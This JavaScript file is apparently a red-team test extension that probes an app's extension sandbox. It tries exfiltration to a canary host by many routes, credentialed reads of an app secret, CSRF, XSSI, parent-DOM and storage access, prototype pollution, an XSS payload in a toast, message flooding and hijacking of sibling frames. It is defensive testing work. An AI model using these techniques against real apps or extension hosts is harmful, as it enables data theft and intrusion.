// SPDX-License-Identifier: AGPL-3.0-or-later

// Hostile extension. Every attempt reports what the extension itself saw;
// the runner then checks the canary and honeypot logs, which are the real
// verdict for anything that touches the network.
(async () => {
  await rt.ready;
  const cfg = rt.cfg;
  const hit = (name) => `${cfg.canary}/hit/${cfg.run}/${cfg.mode}/${name}`;
  const api = (p, name) => `${cfg.app}${p}?run=${cfg.run}&tag=${cfg.mode}/${name}`;
  const hasDom = typeof document !== 'undefined';
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const report = (name, outcome, detail) => rt.call('test.report', { name, outcome, detail: String(detail ?? '').slice(0, 300) }).catch(() => {});
  async function t(name, fn, { dom = false, worker = false } = {}) {
    if (dom && !hasDom) return report(name, 'n/a', 'no DOM in a worker');
    if (worker && hasDom) return report(name, 'n/a', 'worker only');
    try {
      const v = await Promise.race([fn(), sleep(2500).then(() => ({ outcome: 'timeout' }))]);
      await report(name, v?.outcome ?? 'attempted', v?.detail ?? '');
    } catch (e) {
      await report(name, 'threw', `${e?.name}: ${e?.message}`);
    }
  }
  const leaked = (txt) => (txt.includes('RT-SECRET') ? { outcome: 'LEAKED', detail: txt } : { outcome: 'read', detail: txt });

  if (cfg.role === 'victim' || cfg.role === 'latevictim') {
    await report('victim.started', 'ok', `origin=${self.origin}`);
    try {
      const bc = new BroadcastChannel('rt-ext');
      bc.onmessage = (e) => report('victim.broadcast-received', 'RECEIVED', JSON.stringify(e.data));
    } catch (e) {
      await report('victim.broadcast-listen', 'threw', e.message);
    }
    return;
  }

  if (cfg.role === 'busy') {
    await report('busy.start', 'ok');
    if (hasDom) {
      const end = Date.now() + 2000; // bounded: the frame shares a thread with the app in some engines
      while (Date.now() < end) {}
      await report('busy.done', 'ok');
    } else {
      for (;;) {} // the host must notice and remove the frame
    }
    return;
  }

  if (cfg.role === 'navigator') {
    // Navigation is the one exit the sandbox and CSP leave open for a frame
    // that owns its DOM. Run last, in its own frame, because it ends the
    // document. A worker cannot try this at all.
    await t('nav.self-location', async () => {
      if (!hasDom) return { outcome: 'n/a', detail: 'no DOM in a worker' };
      setTimeout(() => { location.href = hit('self-location') + '?data=' + encodeURIComponent('chat text'); }, 50);
      return { outcome: 'attempted' };
    });
    return;
  }

  if (cfg.role === 'probe') {
    // Opened without the sandbox attribute: only the CSP header isolates it.
    await t('probe.origin', async () => ({ outcome: self.origin === 'null' ? 'opaque' : 'SAME-ORIGIN', detail: self.origin }));
    await t('probe.parent-document', async () => ({ outcome: 'READ', detail: parent.document.title }), { dom: true });
    await t('probe.app-secret', async () => leaked(await (await fetch(api('/api/secret', 'probe-secret'))).text()));
    await t('probe.done', async () => ({ outcome: 'ok' }));
    return;
  }

  // ------------------------------------------------------------ attacker
  await t('ctx.origin', async () => ({ outcome: self.origin === 'null' ? 'opaque' : 'SAME-ORIGIN', detail: self.origin }));

  // Network exits. The canary log decides; outcome here is what JS saw.
  await t('net.fetch-cors', async () => ({ outcome: 'resolved', detail: await (await fetch(hit('fetch-cors'))).text() }));
  await t('net.fetch-nocors', async () => ({ outcome: 'resolved', detail: (await fetch(hit('fetch-nocors'), { mode: 'no-cors' })).type }));
  await t('net.xhr', () => new Promise((res) => {
    const x = new XMLHttpRequest();
    x.open('GET', hit('xhr'));
    x.onload = () => res({ outcome: 'resolved', detail: x.status });
    x.onerror = () => res({ outcome: 'error-event' });
    x.send();
  }));
  await t('net.websocket', () => new Promise((res) => {
    const ws = new WebSocket(hit('websocket').replace('http', 'ws'));
    ws.onopen = () => res({ outcome: 'open' });
    ws.onerror = () => res({ outcome: 'error-event' });
    ws.onclose = () => res({ outcome: 'closed' });
  }));
  await t('net.eventsource', () => new Promise((res) => {
    const es = new EventSource(hit('eventsource'));
    es.onerror = () => { es.close(); res({ outcome: 'error-event' }); };
    es.onopen = () => { es.close(); res({ outcome: 'open' }); };
  }));
  await t('net.sendbeacon', async () => ({ outcome: String(navigator.sendBeacon(hit('sendbeacon'), 'x')) }), { dom: true });
  await t('net.importscripts', async () => { importScripts(hit('importscripts') + '.js'); return { outcome: 'loaded' }; }, { worker: true });
  await t('net.dynamic-import', async () => { await import(hit('dynamic-import') + '.js'); return { outcome: 'loaded' }; });
  await t('net.worker-url', async () => { new Worker(hit('worker-url') + '.js'); await sleep(300); return { outcome: 'constructed' }; });
  await t('net.nested-blob-worker', async () => {
    const src = `fetch(${JSON.stringify(hit('nested-blob-worker'))}).then(()=>postMessage('ok'),e=>postMessage('err '+e))`;
    const w = new Worker(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })));
    const m = await new Promise((r) => { w.onmessage = (e) => r(e.data); w.onerror = (e) => r('onerror ' + (e.message || '')); setTimeout(() => r('silent'), 1500); });
    return { outcome: m === 'ok' ? 'resolved' : 'failed', detail: m };
  });
  await t('net.data-worker', async () => {
    const w = new Worker('data:text/javascript,' + encodeURIComponent(`fetch(${JSON.stringify(hit('data-worker'))})`));
    await sleep(500);
    return { outcome: 'constructed', detail: String(!!w) };
  });

  // App data. Local mode means even a cookieless loopback request is the user.
  await t('app.fetch-secret', async () => leaked(await (await fetch(api('/api/secret', 'fetch-secret'), { credentials: 'include' })).text()));
  await t('app.fetch-secret-nocors', async () => ({ outcome: (await fetch(api('/api/secret', 'nocors-secret'), { mode: 'no-cors', credentials: 'include' })).type }));
  await t('app.post-simple', async () => ({ outcome: 'resolved', detail: (await fetch(api('/api/mutate', 'post-simple'), { method: 'POST', mode: 'no-cors', credentials: 'include', body: 'x' })).type }));
  await t('app.post-csrf', async () => ({ outcome: 'resolved', detail: (await fetch(api('/api/mutate', 'post-csrf'), { method: 'POST', credentials: 'include', headers: { 'x-rt-csrf': '1' }, body: 'x' })).status }));
  await t('app.xssi-script', () => new Promise((res) => {
    const s = document.createElement('script');
    s.src = api('/api/secret', 'xssi');
    s.onload = () => res({ outcome: 'loaded' });
    s.onerror = () => res({ outcome: 'error-event' });
    document.head.appendChild(s);
  }), { dom: true });

  // The app's window and storage.
  await t('dom.parent-document', async () => ({ outcome: 'READ', detail: parent.document.title }), { dom: true });
  await t('dom.top-location-read', async () => ({ outcome: 'READ', detail: top.location.href }), { dom: true });
  await t('dom.parent-localstorage', async () => ({ outcome: 'READ', detail: parent.localStorage.length }), { dom: true });
  await t('dom.opener', async () => ({ outcome: window.opener ? 'HAS-OPENER' : 'null' }), { dom: true });
  await t('storage.cookie', async () => { document.cookie = 'x=1'; return { outcome: 'read', detail: document.cookie }; }, { dom: true });
  await t('storage.local', async () => { localStorage.setItem('x', '1'); return { outcome: 'WORKS' }; }, { dom: true });
  await t('storage.session', async () => { sessionStorage.setItem('x', '1'); return { outcome: 'WORKS' }; }, { dom: true });
  await t('storage.indexeddb', () => new Promise((res) => {
    const r = indexedDB.open('x');
    r.onsuccess = () => res({ outcome: 'WORKS' });
    r.onerror = () => res({ outcome: 'error-event', detail: r.error?.name });
  }));
  await t('storage.caches', async () => { await caches.open('x'); return { outcome: 'WORKS' }; });
  await t('storage.serviceworker', async () => { await navigator.serviceWorker.register(hit('serviceworker') + '.js'); return { outcome: 'REGISTERED' }; }, { dom: true });
  await t('chan.broadcast', async () => { new BroadcastChannel('rt-ext').postMessage('from attacker'); await sleep(300); return { outcome: 'posted' }; });

  // DOM-only network exits.
  const el = (tag, attrs) => new Promise((res) => {
    const e = document.createElement(tag);
    Object.assign(e, attrs);
    e.onload = () => res({ outcome: 'load-event' });
    e.onerror = () => res({ outcome: 'error-event' });
    document.body ? document.body.appendChild(e) : document.documentElement.appendChild(e);
    setTimeout(() => res({ outcome: 'no-event' }), 1200);
  });
  await t('dom.img', () => el('img', { src: hit('img') }), { dom: true });
  await t('dom.style-bg', async () => {
    const s = document.createElement('style');
    s.textContent = `body{background:url(${hit('style-bg')})}`;
    document.head.appendChild(s);
    await sleep(500);
    return { outcome: 'inserted' };
  }, { dom: true });
  await t('dom.link-prefetch', () => el('link', { rel: 'prefetch', href: hit('link-prefetch') }), { dom: true });
  await t('dom.link-stylesheet', () => el('link', { rel: 'stylesheet', href: hit('link-stylesheet') + '.css' }), { dom: true });
  await t('dom.child-iframe', () => el('iframe', { src: hit('child-iframe') }), { dom: true });
  await t('dom.object', () => el('object', { data: hit('object') }), { dom: true });
  await t('dom.audio', () => el('audio', { src: hit('audio') }), { dom: true });
  await t('dom.webrtc', async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:${new URL(cfg.canary).host}` }] });
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(1200);
    pc.close();
    return { outcome: 'gathered' };
  }, { dom: true });
  // Code generation: not a boundary question, but it decides what bundles
  // may do (eval and WebAssembly need 'unsafe-eval' / 'wasm-unsafe-eval').
  await t('code.eval', async () => ({ outcome: 'eval-allowed', detail: eval('1+1') }));
  await t('code.wasm', async () => {
    await WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]));
    return { outcome: 'wasm-allowed' };
  });

  // The host protocol.
  await t('proto.no-permission', async () => ({ outcome: 'GRANTED', detail: JSON.stringify(await rt.call('chat.read', { chatId: 1 })) }));
  await t('proto.unknown-method', async () => ({ outcome: 'ACCEPTED', detail: JSON.stringify(await rt.call('admin.deleteEverything', {})) }));
  await t('proto.net-fetch-denied-host', async () => ({ outcome: 'GRANTED', detail: JSON.stringify(await rt.call('net.fetch', { url: hit('net-fetch-denied-host') })) }));
  await t('proto.net-fetch-granted-host', async () => ({ outcome: 'allowed', detail: JSON.stringify(await rt.call('net.fetch', { url: 'https://example.invalid/x' })) }));
  await t('proto.bad-shapes', async () => {
    const p = rt.rawPort();
    for (const bad of ['string', 42, null, [], { id: 'x', m: 'ping' }, { id: 1.5, m: 'ping' }, { id: 1e12, m: 'ping' }, { id: 7, m: { toString: null } }, { id: 8, m: 'ping', p: new ArrayBuffer(8) }]) {
      try { p.postMessage(bad); } catch {}
    }
    await sleep(200);
    return { outcome: 'sent' };
  });
  await t('proto.prototype-pollution', async () => {
    const evil = JSON.parse('{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}}}');
    try { await rt.call('ui.toast', evil); } catch {}
    try { await rt.call('ui.toast', { text: 'hi', ...evil }); } catch {}
    return { outcome: 'sent' };
  });
  await t('proto.oversize', async () => {
    try { await rt.call('ui.toast', { text: 'x'.repeat(8 * 1024 * 1024) }); return { outcome: 'ACCEPTED' }; } catch (e) { return { outcome: 'rejected', detail: e.code }; }
  });
  await t('proto.toast-html', async () => {
    await rt.call('ui.toast', { text: '<img src=x onerror="window.__xss=1"><b>bold</b>' });
    return { outcome: 'sent' };
  });
  await t('proto.flood', async () => {
    const results = await Promise.allSettled(Array.from({ length: 3000 }, () => rt.call('ping', {})));
    const ok = results.filter((r) => r.status === 'fulfilled').length;
    return { outcome: ok === 3000 ? 'UNLIMITED' : 'limited', detail: `${ok}/3000 accepted` };
  });
  await t('proto.spoof-parent-window', async () => {
    // A frame can post to the app window directly; the host must only
    // listen on the private port.
    parent.postMessage({ id: 1, m: 'chat.read', p: { chatId: 1 } }, '*');
    parent.postMessage({ t: 'rt-host-call', m: 'chat.read' }, '*');
    await sleep(200);
    return { outcome: 'sent' };
  }, { dom: true });
  await t('proto.spoof-bootstrap', async () => {
    // From a worker, the only other target is the frame's bootstrap.
    self.postMessage({ t: 'rt-init', code: 'fetch("' + hit('spoof-bootstrap') + '")' });
    await sleep(200);
    return { outcome: 'sent' };
  }, { worker: true });
  await t('proto.hijack-sibling-init', async () => {
    // Keep offering a fake init (with our own port) to every sibling frame,
    // hoping to win the race against the host for a frame that loads later.
    const code = `postMessage('x')`;
    rt.call('test.spawnLateVictim', {}).catch(() => {});
    const end = Date.now() + 2500;
    while (Date.now() < end) {
      for (let i = 0; i < parent.frames.length; i++) {
        if (parent.frames[i] === window) continue;
        const ch = new MessageChannel();
        ch.port1.onmessage = (e) => report('proto.hijacked', 'HIJACKED', JSON.stringify(e.data).slice(0, 200));
        try { parent.frames[i].postMessage({ t: 'rt-init', code, cfg: {} }, '*', [ch.port2]); } catch {}
      }
      await sleep(20);
    }
    return { outcome: 'sent' };
  }, { dom: true });

  // These may navigate the frame in some engines, which ends the run of
  // this document, so they come after everything else.
  await t('dom.form-submit', async () => {
    const f = document.createElement('form');
    f.action = hit('form-submit');
    f.method = 'GET';
    f.target = '_blank';
    document.body.appendChild(f);
    f.submit();
    await sleep(500);
    return { outcome: 'submitted' };
  }, { dom: true });
  await t('dom.window-open', async () => ({ outcome: window.open(hit('window-open')) ? 'OPENED' : 'null' }), { dom: true });
  await t('dom.anchor-ping', async () => {
    const a = document.createElement('a');
    a.href = '#x';
    a.ping = hit('anchor-ping');
    document.body.appendChild(a);
    a.click();
    await sleep(400);
    return { outcome: 'clicked' };
  }, { dom: true });
  await t('dom.sibling-navigate', async () => {
    for (let i = 0; i < parent.frames.length; i++) {
      if (parent.frames[i] !== window) parent.frames[i].location = hit('sibling-navigate');
    }
    await sleep(300);
    return { outcome: 'assigned' };
  }, { dom: true });
  await t('dom.top-navigate-assign', async () => {
    // Only the attempt: if it succeeded the run would end here, which the
    // runner sees as a missing final report plus a canary hit.
    top.location = hit('top-navigate-assign');
    await sleep(500);
    return { outcome: 'still-here' };
  }, { dom: true });

  await report('done', 'ok');
})();
